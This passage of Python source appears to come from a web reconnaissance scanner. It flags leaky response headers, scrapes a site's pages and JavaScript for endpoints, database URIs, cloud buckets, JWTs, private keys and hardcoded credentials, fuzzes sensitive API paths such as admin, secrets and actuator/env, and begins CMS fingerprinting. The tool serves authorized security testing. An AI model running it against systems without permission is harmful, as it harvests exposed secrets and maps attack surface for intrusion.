        "x-powered-by": ("Backend stack disclosed", "low"),
        "x-aspnet-version": ("ASP.NET version disclosed", "low"),
        "x-aspnetmvc-version": ("ASP.NET MVC version disclosed", "low"),
        "x-generator": ("CMS/generator disclosed", "low"),
        "x-drupal-cache": ("Drupal fingerprint", "info"),
        "x-backend-server": ("Internal backend hostname leaked", "medium"),
        "x-served-by": ("Internal node/CDN name", "info"),
        "x-amz-cf-id": ("AWS CloudFront", "info"),
        "x-debug-token": ("Debug token exposed (Symfony profiler)", "medium"),
        "x-debug-token-link": ("Symfony profiler link exposed", "high"),
        "x-runtime": ("Response timing leak (Rails)", "info"),
        "x-request-id": ("Request correlation id", "info"),
        "via": ("Proxy chain disclosed", "info"),
        "x-cache": ("Cache layer", "info"),
        "x-real-ip": ("Client IP echoed back", "low"),
        "x-forwarded-for": ("Forwarding chain echoed back", "low"),
        "x-kubernetes-pod": ("Kubernetes pod name leaked", "medium"),
        "x-envoy-upstream-service-time": ("Envoy/Istio mesh", "info"),
    }
    for k, v in resp.headers.items():
        lk = k.lower()
        if lk in LEAKY:
            desc, sev = LEAKY[lk]
            result["notable_headers"].append(
                {"name": k, "value": str(v)[:120], "note": desc, "severity": sev})
        elif lk not in STANDARD and lk.startswith("x-"):
            result["notable_headers"].append(
                {"name": k, "value": str(v)[:120], "note": "Non-standard header", "severity": "info"})

    result["summary"] = {
        "status": resp.status_code,
        "redirects": max(0, len(result["redirect_chain"]) - 1),
        "req_headers": len(result["request"].get("headers", [])),
        "resp_headers": result["response"]["header_count"],
        "cookies": len(result["cookies"]),
        "notable": len(result["notable_headers"]),
        "risky_methods": len(result["methods"].get("risky", [])),
    }
    return result


def scan_content_intel(domain):
    """
    Content Intelligence — scrapes the homepage HTML + all first-party JS
    files for *interesting* material, not just secrets:
      • Endpoints & relative paths (LinkFinder-style)
      • Absolute URLs split into internal vs external / third-party sources
      • API endpoints (/api, /graphql, /v1, /oauth, /token ...)
      • Database connection URIs (mongodb, postgres, mysql, redis, jdbc ...)
      • Cloud storage (AWS S3 / GCS / Azure Blob / Firebase)
      • Emails, public IP addresses, internal hostnames
      • Sensitive hints (JWTs, private keys, auth headers, basic-auth URLs,
        source maps, credential-like assignments, risky code comments)

    Detection/inventory only — for recon on assets you are authorized to test.
    """
    if not HAS_REQUESTS:
        return {"error": "requests required"}

    import re as _re
    import urllib.parse as _up
    import threading as _thr

    UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"}
    MAX_JS, MAX_PER_CAT, PER_FILE_LIMIT = 20, 200, 800_000

    RE_ENDPOINT = _re.compile(
        r'''(?:"|')((?:[a-zA-Z][a-zA-Z0-9+.\-]{1,9}://|//)[^\s"'<>]{2,}'''
        r'''|/[a-zA-Z0-9_\-][a-zA-Z0-9_\-/.%?=&:@]{1,120}'''
        r'''|[a-zA-Z0-9_\-/]{1,40}\.(?:json|js|php|aspx?|jsp|action|do|xml|txt|yml|yaml|env|config|bak|sql|graphql|api)(?:\?[^\s"'<>]{0,80})?)(?:"|')''')
    RE_FULLURL   = _re.compile(r'https?://[^\s"\'<>\\)]{4,200}')
    RE_DB        = _re.compile(r'(?i)\b((?:mongodb(?:\+srv)?|postgres(?:ql)?|mysql|mariadb|rediss?|amqp|elasticsearch|clickhouse|cassandra|couchbase|ldaps?|ftp|jdbc:[a-z0-9]+)://[^\s"\'<>]{4,180})')
    RE_S3        = _re.compile(r'(?i)\b([a-z0-9][a-z0-9.\-]{1,60}\.s3(?:[.\-][a-z0-9\-]+)?\.amazonaws\.com|s3://[a-z0-9._\-]{3,63}|s3[.\-][a-z0-9\-]*\.amazonaws\.com/[a-z0-9._\-]{3,63})')
    RE_GCS       = _re.compile(r'(?i)\b(storage\.googleapis\.com/[a-z0-9._\-]{3,63}|[a-z0-9._\-]{3,63}\.storage\.googleapis\.com)')
    RE_AZURE     = _re.compile(r'(?i)\b([a-z0-9]{3,40}\.blob\.core\.windows\.net(?:/[^\s"\'<>]{0,80})?)')
    RE_FIREBASE  = _re.compile(r'(?i)\b([a-z0-9\-]{3,60}\.(?:firebaseio\.com|firebaseapp\.com|web\.app))')
    RE_EMAIL     = _re.compile(r'\b[a-zA-Z0-9._%+\-]{1,64}@[a-zA-Z0-9.\-]{2,60}\.[a-zA-Z]{2,12}\b')
    RE_IPV4      = _re.compile(r'\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b')
    RE_INTHOST   = _re.compile(r'(?i)\b((?:[a-z0-9\-]{1,40}\.)+(?:local|internal|intranet|corp|lan|staging|localhost)(?::\d{2,5})?)\b')
    RE_JWT       = _re.compile(r'\beyJ[A-Za-z0-9_\-]{8,}\.eyJ[A-Za-z0-9_\-]{6,}\.[A-Za-z0-9_\-]{6,}')
    RE_PRIVKEY   = _re.compile(r'-----BEGIN (?:RSA |EC |DSA |OPENSSH |PGP )?PRIVATE KEY-----')
    RE_AUTHHDR   = _re.compile(r'(?i)authorization["\']?\s*[:=]\s*["\']?(?:bearer|basic)\s+[A-Za-z0-9._\-/+=]{8,}')
    RE_BASICAUTH = _re.compile(r'https?://[^\s"\'<>/:@]{1,40}:[^\s"\'<>/:@]{1,40}@[^\s"\'<>]{3,}')
    RE_SOURCEMAP = _re.compile(r'(?i)sourceMappingURL=([^\s"\'*]{2,120})')
    RE_CREDASSIGN= _re.compile(r'(?i)\b(password|passwd|pwd|secret|token|api[_\-]?key|access[_\-]?key|auth|private[_\-]?key|client[_\-]?secret)["\']?\s*[:=]\s*["\']([^"\'\s]{4,80})["\']')
    RE_COMMENT   = _re.compile(r'(?i)(?:(?<![:/])//|/\*|<!--)\s*([^\n\r*]{0,160}?\b(?:todo|fixme|hack|xxx|password|secret|api[_\s\-]?key|deprecated|backdoor|do not|remove before|temporary|hardcoded|debug)\b[^\n\r*]{0,120})')
    RE_SCRIPTSRC = _re.compile(r'(?i)<script[^>]+src=["\']([^"\'> ]+)["\']')
    RE_INLINE    = _re.compile(r'(?is)<script(?![^>]*\bsrc=)[^>]*>(.*?)</script>')
    API_HINT     = _re.compile(r'(?i)(/api/|/api$|/graphql|/v\d+/|/rest/|/oauth|/token\b|/auth/|/gql\b)')
    # Low-value static assets we don't want cluttering the endpoint/URL lists.
    STATIC_RE    = _re.compile(r'(?i)\.(?:css|js|mjs|map|png|jpe?g|gif|svg|webp|ico|bmp|avif|'
                               r'woff2?|ttf|eot|otf|mp4|webm|mp3|wav|ogg|pdf|zip|gz|woff|json)(?:[?#].*)?$')
    def _is_static(s):
        try:
            return bool(STATIC_RE.search(s.split("?")[0].split("#")[0]))
        except Exception:
            return False

    SKIP_CDNS = ["jquery","bootstrap","google-analytics","googletagmanager","facebook.net",
                 "cdn.jsdelivr","cdnjs.cloudflare","unpkg.com","ajax.googleapis","gstatic.com",
                 "hotjar","intercom","segment.io","mixpanel","recaptcha","newrelic","datadog",
                 "sentry-cdn","bugsnag","polyfill.io","fontawesome"]

    # Documentation / reference domains that show up inside library comments &
    # JSDoc (e.g. MDN URLs like .../Web/API/... match the "/api/" hint). These
    # are noise, never the target's own infrastructure — drop them entirely.
    DOC_HOSTS = ("developer.mozilla.org", "mozilla.org", "w3.org", "w3schools.com",
                 "html5rocks.com", "stackoverflow.com", "stackexchange.com",
                 "caniuse.com", "npmjs.com", "npmjs.org", "jquery.com", "reactjs.org",
                 "react.dev", "angular.io", "vuejs.org", "developer.chrome.com",
                 "developer.android.com", "developer.apple.com", "docs.microsoft.com",
                 "learn.microsoft.com", "developers.google.com", "web.dev", "wikipedia.org",
                 "schema.org", "opensource.org", "gnu.org", "creativecommons.org",
                 "github.io", "readthedocs.io", "medium.com", "css-tricks.com")

    def _is_doc_host(h):
        return any(h == d or h.endswith("." + d) for d in DOC_HOSTS)

    def host_of(u):
        try:
            return _up.urlparse(u if "://" in u else "http://" + u).netloc.lower().split(":")[0]
        except Exception:
            return ""

    def is_internal(h):
        return (not h) or h == domain or h.endswith("." + domain)

    def norm(u, scheme):
        u = u.strip()
        if u.startswith("//"):   return "https:" + u
        if u.startswith(("http://", "https://")): return u
        if u.startswith("/"):    return f"{scheme}://{domain}{u}"
        return f"{scheme}://{domain}/" + u.lstrip("./")

    # ── gather sources ──
    sources, js_urls = [], []
    homepage, used_scheme = None, "https"
    for scheme in ("https", "http"):
        try:
            r = requests.get(f"{scheme}://{domain}", timeout=8, verify=False,
                             allow_redirects=True, headers=UA)
            if r.text:
                homepage, used_scheme = r.text, scheme
                break
        except Exception:
            continue
    if homepage is None:
        return {"error": "Homepage unreachable — nothing to scrape"}

    sources.append(("(homepage HTML)", homepage[:PER_FILE_LIMIT]))
    inline_n = 0
    for m in RE_INLINE.finditer(homepage):
        blk = m.group(1)
        if blk and blk.strip():
            inline_n += 1
            sources.append(("(inline script)", blk[:PER_FILE_LIMIT]))

    seen_js = set()
    for m in RE_SCRIPTSRC.finditer(homepage):
        raw = m.group(1)
        if any(c in raw.lower() for c in SKIP_CDNS):
            continue
        u = norm(raw, used_scheme)
        if is_internal(host_of(u)) and u not in seen_js:
            seen_js.add(u); js_urls.append(u)
        if len(js_urls) >= MAX_JS:
            break

    _lock = _thr.Lock()
    def fetch_js(u):
        try:
            r = requests.get(u, timeout=8, verify=False, headers=UA)
            if r.status_code == 200 and r.text:
                with _lock:
                    sources.append((u.split("?")[0][-80:], r.text[:PER_FILE_LIMIT]))
        except Exception:
            pass
    if js_urls:
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
            list(ex.map(fetch_js, js_urls))

        # Follow one level of webpack/Vite chunk references. SPAs load a small
        # entry bundle that names dozens of chunks, and the interesting material
        # (DB URIs, internal hosts, API routes) lives in those chunks.
        chunk_urls, seen_chunks = [], set(js_urls)
        for label, text in list(sources):
            if not label.endswith((".js", ".mjs")) and "(inline" not in label:
                continue
            for m in _re.finditer(r'["\']([\w./\-]{3,120}?\.m?js)(?:\?[\w=&.\-]{0,40})?["\']', text or ""):
                cand = m.group(1)
                if any(c in cand.lower() for c in SKIP_CDNS):
                    continue
                if not any(k in cand for k in ("chunk", "static/js", "assets/", "/js/",
                                               "bundle", "main", "vendor", "app")):
                    continue
                cu = norm(cand, used_scheme)
                if is_internal(host_of(cu)) and cu not in seen_chunks:
                    seen_chunks.add(cu)
                    chunk_urls.append(cu)
        chunk_urls = chunk_urls[:MAX_JS]
        if chunk_urls:
            with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
                list(ex.map(fetch_js, chunk_urls))
            js_urls = list(js_urls) + chunk_urls

    # ── extract ──
    cats = {k: {} for k in ("endpoints", "urls_internal", "urls_external", "api_endpoints",
                            "databases", "cloud_storage", "emails", "ip_addresses",
                            "internal_hosts", "sensitive")}

    def put(cat, value, src, extra=None):
        value = (value or "").strip()
        if not value:
            return
        d = cats[cat]
        # Sensitive values (tokens, JWTs, credentials, keys) shown in full;
        # other categories capped to keep the payload sane.
        cap = 2000 if cat == "sensitive" else 300
        if value not in d and len(d) < MAX_PER_CAT:
            d[value] = dict({"value": value[:cap], "source": src}, **(extra or {}))

    def add_url(u, label):
        """Route a URL: internal (keep non-static full URL) vs external (collapse
        to unique host — the valuable 'who does this site talk to' signal)."""
        h = host_of(u)
        if _is_doc_host(h):
            return   # MDN / W3C / docs references in library comments — noise
        is_api = bool(API_HINT.search(u))
        if is_internal(h):
            if is_api:
                put("api_endpoints", u, label)
            if not _is_static(u):
                put("urls_internal", u, label)
        else:
            # collapse third-party asset URLs to their host
            if is_api and not _is_static(u):
                put("api_endpoints", u, label)
            put("urls_external", h or u, label)

    for label, text in sources:
        if not text:
            continue
        for m in RE_ENDPOINT.finditer(text):
            ep = m.group(1)
            if not ep or len(ep) < 2:
                continue
            if ep.startswith(("http://", "https://", "//")):
                add_url(ep if "://" in ep else "https:" + ep, label)
            elif "://" in ep:
                # non-web scheme (mongodb://, ftp://, ws://…) — handled by the
                # dedicated database/cloud categories, not the endpoint list
                continue
            else:
                if API_HINT.search(ep):
                    put("api_endpoints", ep, label)
                if not _is_static(ep):     # drop .css/.js/img/font endpoints
                    put("endpoints", ep, label)
        for m in RE_FULLURL.finditer(text):
            add_url(m.group(0), label)
        for m in RE_DB.finditer(text):
            put("databases", m.group(1), label, {"kind": "database uri", "severity": "critical"})
        for rx, kind in ((RE_S3, "AWS S3"), (RE_GCS, "Google Cloud Storage"),
                         (RE_AZURE, "Azure Blob"), (RE_FIREBASE, "Firebase")):
            for m in rx.finditer(text):
                put("cloud_storage", m.group(1), label, {"kind": kind})
        for m in RE_EMAIL.finditer(text):
            put("emails", m.group(0), label)
        for m in RE_IPV4.finditer(text):
            ip = m.group(0)
            if ip not in ("0.0.0.0", "127.0.0.1") and not ip.startswith(("0.", "255.")):
                put("ip_addresses", ip, label)
        for m in RE_INTHOST.finditer(text):
            put("internal_hosts", m.group(1), label)
        for m in RE_JWT.finditer(text):
            put("sensitive", m.group(0), label, {"kind": "JWT token", "severity": "high"})
        for m in RE_PRIVKEY.finditer(text):
            put("sensitive", m.group(0), label, {"kind": "Private key", "severity": "critical"})
        for m in RE_AUTHHDR.finditer(text):
            put("sensitive", m.group(0), label, {"kind": "Authorization header", "severity": "high"})
        for m in RE_BASICAUTH.finditer(text):
            put("sensitive", m.group(0), label, {"kind": "Basic-auth URL", "severity": "high"})
        for m in RE_SOURCEMAP.finditer(text):
            put("sensitive", m.group(1), label, {"kind": "Source map", "severity": "low"})
        for m in RE_CREDASSIGN.finditer(text):
            val = m.group(2)
            put("sensitive", f"{m.group(1)} = {val}", label,
                {"kind": "Credential-like assignment", "severity": "high"})
        for m in RE_COMMENT.finditer(text):
            put("sensitive", m.group(1).strip()[:140], label, {"kind": "Risky code comment", "severity": "low"})

    result = {
        "domain": domain,
        "sources_scanned": {"html": 1, "inline_scripts": inline_n,
                            "js_files": len(js_urls), "js_urls": js_urls[:40]},
        "categories": {k: list(v.values()) for k, v in cats.items()},
        "counts": {k: len(v) for k, v in cats.items()},
    }
    result["total"] = sum(result["counts"].values())
    return result



# ═══════════════════════════════════════════════════════════════════
# MODULE: API ENDPOINT FUZZER
# ═══════════════════════════════════════════════════════════════════
def scan_api_fuzzer(domain):
    """
    Smart API discovery.
    Confirms a base API path exists first — stops if nothing responds.
    Then probes common endpoints under the confirmed base.
    """
    import threading as _thr
    import random
    import string as _str

    result = {
        "domain":     domain,
        "base_found": None,
        "bases_found": [],
        "endpoints":  [],
        "graphql":    None,
        "specs":      [],
        "discovered": [],
        "total":      0,
    }

    API_BASES = ["/api", "/api/v1", "/api/v2", "/api/v3", "/v1", "/v2", "/v3",
                 "/rest", "/service", "/services", "/wp-json", "/wp-json/wp/v2",
                 "/graphql", "/_api", "/api/public", "/api/internal", "/backend",
                 "/gateway", "/oauth", "/.netlify/functions", "/api/rest"]

    # Root-level specification / documentation endpoints. These are probed
    # ALWAYS — independent of whether a base path is found — because a site can
    # expose its whole API surface here even when /api itself returns HTML.
    ROOT_SPECS = [
        ("/swagger.json",                     "Swagger spec",              "high"),
        ("/swagger/v1/swagger.json",          "Swagger spec (ASP.NET)",    "high"),
        ("/openapi.json",                     "OpenAPI spec",              "high"),
        ("/openapi.yaml",                     "OpenAPI spec (YAML)",       "high"),
        ("/v2/api-docs",                      "Springfox API docs",        "high"),
        ("/v3/api-docs",                      "SpringDoc OpenAPI",         "high"),
        ("/api-docs",                         "API docs",                  "medium"),
        ("/swagger-ui.html",                  "Swagger UI",                "medium"),
        ("/swagger-ui/index.html",            "Swagger UI",                "medium"),
        ("/redoc",                            "ReDoc UI",                  "medium"),
        ("/graphiql",                         "GraphiQL IDE",              "high"),
        ("/playground",                       "GraphQL Playground",        "high"),
        ("/.well-known/openid-configuration", "OIDC discovery",            "medium"),
        ("/.well-known/oauth-authorization-server", "OAuth metadata",      "medium"),
        ("/.well-known/security.txt",         "security.txt",              "info"),
        ("/wp-json/wp/v2/users",              "WordPress user enumeration","high"),
        ("/wp-json",                          "WordPress REST root",       "medium"),
        ("/actuator",                         "Spring Actuator root",      "high"),
        ("/actuator/health",                  "Spring Actuator health",    "medium"),
        ("/actuator/env",                     "Spring Actuator env",       "critical"),
        ("/actuator/mappings",                "Spring Actuator mappings",  "high"),
        ("/manifest.json",                    "App manifest",              "info"),
        ("/api/config",                       "API config",                "high"),
        ("/config.json",                      "Config JSON",               "high"),
        ("/env.js",                           "Runtime env JS",            "high"),
        ("/_next/data",                       "Next.js data routes",       "medium"),
    ]

    ENDPOINT_PATHS = [
        ("/users",          "Users list",           "high"),
        ("/users/me",       "Current user info",    "high"),
        ("/user",           "User endpoint",        "high"),
        ("/accounts",       "Accounts",             "high"),
        ("/customers",      "Customers",            "high"),
        ("/orders",         "Orders",               "high"),
        ("/products",       "Products",             "medium"),
        ("/admin",          "Admin endpoint",       "critical"),
        ("/admin/users",    "Admin user list",      "critical"),
        ("/auth/login",     "Auth login",           "medium"),
        ("/login",          "Login endpoint",       "medium"),
        ("/register",       "Registration",         "medium"),
        ("/token",          "Token endpoint",       "high"),
        ("/refresh",        "Token refresh",        "high"),
        ("/config",         "Config endpoint",      "high"),
        ("/settings",       "Settings",             "medium"),
        ("/debug",          "Debug endpoint",       "critical"),
        ("/metrics",        "Metrics",              "medium"),
        ("/health",         "Health check",         "low"),
        ("/status",         "Status endpoint",      "low"),
        ("/version",        "Version disclosure",   "low"),
        ("/info",           "Info endpoint",        "low"),
        ("/docs",           "API docs",             "medium"),
        ("/swagger",        "Swagger UI",           "medium"),
        ("/swagger.json",   "Swagger JSON",         "medium"),
        ("/openapi.json",   "OpenAPI spec",         "medium"),
        ("/redoc",          "ReDoc",                "medium"),
        ("/keys",           "Keys endpoint",        "critical"),
        ("/secrets",        "Secrets",              "critical"),
        ("/tokens",         "Tokens list",          "high"),
        ("/export",         "Data export",          "high"),
        ("/logs",           "Logs endpoint",        "high"),
        ("/files",          "Files endpoint",       "high"),
        ("/upload",         "Upload endpoint",      "high"),
        ("/backup",         "Backup endpoint",      "high"),
        ("/events",         "Events",               "medium"),
        ("/search",         "Search endpoint",      "low"),
        ("/graphql",        "GraphQL under base",   "high"),
    ]

    # Baseline: probe a random path to detect catch-all servers
    _rnd = "/" + "".join(random.choices(_str.ascii_lowercase, k=12))
    base_url = None
    _catch_all_status = None
    _catch_all_size   = -1

    UA_H = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36", "Accept": "application/json"}
    _lock0 = _thr.Lock()

    def _generic(r):
        """Catch-all / soft-404 response — carries no information."""
        if r is None:
            return True
        if _catch_all_status is not None and r.status_code == _catch_all_status \
           and abs(len(r.content) - _catch_all_size) <= max(256, _catch_all_size * 0.15):
            return True
        return _looks_soft_404(r)

    scheme_used = "https"
    for scheme in ["https", "http"]:
        try:
            _br = requests.get(f"{scheme}://{domain}{_rnd}", timeout=5,
                verify=False, allow_redirects=False, headers=UA_H)
            _catch_all_status = _br.status_code
            _catch_all_size   = len(_br.content)
            scheme_used = scheme
            break
        except Exception:
            continue

    def _looks_api(r):
        ct = r.headers.get("Content-Type", "").lower()
        try:
            body = r.text[:300].strip()
        except Exception:
            body = ""
        return ("json" in ct or "api" in ct or body.startswith("{") or body.startswith("[")
                or r.status_code in (401, 405, 422))

    # ── Collect EVERY responding base, not just the first one ──
    def _probe_base(base):
        for scheme in ([scheme_used] if scheme_used else ["https", "http"]):
            try:
                r = requests.get(f"{scheme}://{domain}{base}", timeout=5,
                                 verify=False, allow_redirects=False, headers=UA_H)
            except Exception:
                continue
            if r.status_code not in (200, 401, 403, 405, 422) or _generic(r):
                continue
            if _looks_api(r):
                return (base, f"{scheme}://{domain}{base}", r.status_code, len(r.content))
        return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=12) as ex:
        for found in ex.map(_probe_base, API_BASES):
            if found:
                result["bases_found"].append(
                    {"path": found[0], "status": found[2], "size": found[3]})
                if base_url is None:
                    base_url = found[1]
                    result["base_found"] = found[0]

    # ── ALWAYS probe root-level specs/docs, even with no API base ──
    def _probe_spec(item):
        path, name, sev = item
        try:
            r = requests.get(f"{scheme_used}://{domain}{path}", timeout=5,
                             verify=False, allow_redirects=False, headers=UA_H)
        except Exception:
            return None
        if r.status_code not in (200, 401, 403) or _generic(r):
            return None
        ct = r.headers.get("Content-Type", "").lower()
        try:
            body = r.text[:400]
        except Exception:
            body = ""
        low = body.lower()
        # Require it to actually look like a spec/doc, not the site's HTML shell
        looks_real = (
            "json" in ct or "yaml" in ct
            or body.strip().startswith(("{", "[", "openapi", "swagger"))
            or any(k in low for k in ("swagger", "openapi", "graphiql", "redoc",
                                      "\"paths\"", "actuator", "wp-json", "_links",
                                      "issuer", "authorization_endpoint"))
        )
        if not looks_real:
            return None
        return {"path": path, "name": name, "severity": sev,
                "status": r.status_code, "size": len(r.content),
                "content_type": ct[:40]}

    with concurrent.futures.ThreadPoolExecutor(max_workers=12) as ex:
        for s in ex.map(_probe_spec, ROOT_SPECS):
            if s:
                result["specs"].append(s)

    # ── Harvest REAL API paths out of the site's own JavaScript ──
    # Guessing is a fallback; the app's bundles usually name the exact routes.
    discovered_paths = set()
    try:
        import re as _re2
        html = requests.get(f"{scheme_used}://{domain}", timeout=8, verify=False,
                            headers=UA_H, allow_redirects=True).text[:600_000]
        js_srcs = []
        for m in _re2.finditer(r'<script[^>]+src=["\']([^"\'> ]+)["\']', html, _re2.I):
            u = m.group(1).strip()
            if u.startswith("//"):
                u = "https:" + u
            elif u.startswith("/"):
                u = f"{scheme_used}://{domain}{u}"
            elif not u.startswith("http"):
                u = f"{scheme_used}://{domain}/{u.lstrip('./')}"
            js_srcs.append(u)
        blobs = [html]

        def _grab(u):
            try:
                rr = requests.get(u, timeout=7, verify=False, headers=UA_H)
                if rr.status_code == 200:
                    return rr.text[:400_000]
            except Exception:
                pass
            return ""
        if js_srcs:
            with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
                blobs.extend([b for b in ex.map(_grab, js_srcs[:12]) if b])

        API_PATH_RE = _re2.compile(
            r'["\'](/(?:api|rest|v\d|graphql|oauth|auth|wp-json|_api|services?)'
            r'[A-Za-z0-9_\-/.]{0,60})["\']')
        for b in blobs:
            for m in API_PATH_RE.finditer(b):
                p = m.group(1)
                if 3 < len(p) <= 70 and not p.endswith((".js", ".css", ".png", ".svg", ".map")):
                    discovered_paths.add(p)
    except Exception:
        pass
    discovered_paths = sorted(discovered_paths)[:40]

    def _probe_discovered(path):
        try:
            r = requests.get(f"{scheme_used}://{domain}{path}", timeout=5,
                             verify=False, allow_redirects=False, headers=UA_H)
        except Exception:
            return None
        if r.status_code in (404, 410) or _generic(r):
            return None
        if not _looks_api(r):
            return None
        sev = "high" if any(k in path.lower() for k in
                            ("admin", "user", "token", "key", "secret", "config",
                             "debug", "internal", "export", "backup")) else "medium"
        return {"path": path, "name": "Discovered in JS", "severity": sev,
                "status": r.status_code, "size": len(r.content),
                "source": "js_discovery"}

    if discovered_paths:
        with concurrent.futures.ThreadPoolExecutor(max_workers=12) as ex:
            for d in ex.map(_probe_discovered, discovered_paths):
                if d:
                    result["discovered"].append(d)

    # GraphQL check — probe candidates in parallel, bounded
    def _probe_gql(gql):
        for scheme in ["https", "http"]:
            try:
                r = requests.post(f"{scheme}://{domain}{gql}", json={"query": "{__typename}"},
                                  timeout=4, verify=False,
                                  headers={"Content-Type": "application/json",
                                           "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            except Exception:
                continue
            body = r.text[:500].lower()
            ct = r.headers.get("Content-Type", "").lower()
            raw = (r.text or "").lstrip()
            # A real GraphQL endpoint answers with JSON. Matching loose keywords
            # inside an HTML page produced false positives (a 300 KB login page
            # containing the word "data" is not a GraphQL API).
            is_json = "json" in ct or raw.startswith(("{", "["))
            if not is_json or _looks_soft_404(r):
                continue
            if r.status_code in (200, 400) and any(k in body for k in ("__typename", "\"data\"", "\"errors\"", "graphql")):
                introspection = "__typename" in body or '"data"' in r.text
                return {
                    "path": gql, "status": r.status_code,
                    "severity": "high" if introspection else "medium",
                    "size": len(r.content),
                    "detail": ("GraphQL — introspection enabled" if introspection
                               else "GraphQL — returns errors (restricted)"),
                }
        return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
        for g in ex.map(_probe_gql, ["/graphql", "/api/graphql", "/v1/graphql", "/query", "/gql"]):
            if g:
                result["graphql"] = g
                break

    # NOTE: no early bail-out. Root specs and JS-discovered paths are valuable
    # findings on their own, even when no /api base responds.
    if base_url:
        ENDPOINTS = ENDPOINT_PATHS

        _lock = _thr.Lock()

        # Some APIs answer 200-JSON for ANY sub-path. Fingerprint that first,
        # otherwise every guessed endpoint looks like a real discovery.
        _api_ca_status, _api_ca_size = None, -1
        try:
            _rp = "/" + "".join(random.choices(_str.ascii_lowercase, k=14))
            _rr = requests.get(f"{base_url}{_rp}", timeout=5, verify=False,
                               allow_redirects=False, headers=UA_H)
            _api_ca_status, _api_ca_size = _rr.status_code, len(_rr.content)
        except Exception:
            pass

        def check_ep(ep):
            path, name, sev = ep
            try:
                r = requests.get(
                    f"{base_url}{path}", timeout=5,
                    verify=False, allow_redirects=False,
                    headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
                             "Accept": "application/json"}
                )
                # Identical to the response for a random path → not a discovery
                if _api_ca_status is not None and r.status_code == _api_ca_status \
                   and abs(len(r.content) - _api_ca_size) <= max(32, _api_ca_size * 0.10):
                    return
                if _looks_soft_404(r):
                    return
                if r.status_code in (200, 401, 403, 405, 422):
                    actual = sev
                    if r.status_code in (401, 403):
                        actual = {"critical": "high", "high": "medium",
                                  "medium": "low"}.get(sev, sev)
                    with _lock:
                        result["endpoints"].append({
                            "path":     f"{result['base_found']}{path}",
                            "name":     name,
                            "severity": actual,
                            "status":   r.status_code,
                            "json":     "json" in r.headers.get("Content-Type", ""),
                            "size":     len(r.content),
                        })
            except Exception:
                pass

        with concurrent.futures.ThreadPoolExecutor(max_workers=15) as ex:
            list(ex.map(check_ep, ENDPOINTS))

        # Final safety net: many endpoints sharing one status AND size are the
        # same generic response, not distinct endpoints.
        result["endpoints"] = _drop_uniform_findings(result["endpoints"], min_group=6)

        result["endpoints"].sort(
            key=lambda x: {"critical": 0, "high": 1, "medium": 2,
                           "low": 3, "info": 4}.get(x["severity"], 5)
        )

    result["total"] = (len(result["endpoints"]) + len(result["specs"])
                       + len(result["discovered"]) + (1 if result["graphql"] else 0))
    if result["total"] == 0:
        result["error"] = "No API surface detected (no base, specs, GraphQL or JS-referenced routes)"
    return result



# ═══════════════════════════════════════════════════════════════
# MODULE: CMS DEEP SCAN (WordPress / Joomla / Drupal / PrestaShop / Magento)
# ═══════════════════════════════════════════════════════════════
# Detect the CMS first, then run only that CMS's checks. Firing WordPress
# probes at a Drupal site is noise in the report and wasted requests at the
# target, so nothing CMS-specific runs until detection is confident.
#
# Detection deliberately ignores the bare product name in page text. A blog
# post about WordPress contains the word "WordPress"; a WordPress site serves
# /wp-content/ paths, a generator meta, or a wp-login form. Only the latter
# count, which is why an article about a CMS is not reported as running it.

# Proper display names: .title() turns "wordpress" into "Wordpress".
_CMS_NAMES = {"wordpress": "WordPress", "joomla": "Joomla", "drupal": "Drupal",
              "prestashop": "PrestaShop", "magento": "Magento"}


def _cms_name(cms):
    return _CMS_NAMES.get(cms, (cms or "").title())


_CMS_UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                         "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
           "Accept": "*/*"}


def _cms_get(domain, path, timeout=8, allow_redirects=True, method="GET", data=None,
             headers=None):
    """Fetch a path over https then http. Returns a response or None."""
    if not HAS_REQUESTS:
        return None
    h = dict(_CMS_UA)
    if headers:
        h.update(headers)
    for scheme in ("https", "http"):
        try:
            return requests.request(method, f"{scheme}://{domain}{path}", headers=h,
                                    data=data, timeout=timeout, verify=False,
                                    allow_redirects=allow_redirects)
        except Exception:
            continue
    return None


# Each signal is (weight, where, pattern, what it proves). Weight 3 is on its
# own conclusive; weight 1 needs corroboration.
_CMS_SIGNALS = {
    "wordpress": [
        (3, "body", r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']\s*WordPress', "generator meta"),
        (3, "body", r'/wp-content/(?:themes|plugins|uploads)/', "wp-content asset path"),
        (3, "body", r'/wp-includes/(?:js|css)/', "wp-includes asset path"),
        (2, "body", r'<generator>https?://wordpress\.org', "RSS generator"),
        (2, "header", r'x-pingback:[^\n]*xmlrpc\.php', "X-Pingback header"),
        (1, "body", r'wp-json/wp/v2', "REST API link"),
        (1, "body", r'wp-embed\.min\.js', "wp-embed script"),
    ],
    "joomla": [
        (3, "body", r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']\s*Joomla', "generator meta"),
        (3, "body", r'/media/(?:system|jui)/js/', "Joomla media path"),
        (3, "body", r'(?:index\.php\?option=|/)com_[a-z_]{3,}', "com_ component"),
        (2, "body", r'/templates/[a-z0-9_\-]+/css/', "Joomla template path"),
        (1, "body", r'joomla\.javascript', "Joomla JS namespace"),
    ],
    "drupal": [
        (3, "body", r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']\s*Drupal', "generator meta"),
        (3, "header", r'x-generator:[^\n]*drupal', "X-Generator header"),
        (3, "body", r'/sites/(?:default|all)/(?:files|modules|themes)/', "Drupal sites path"),
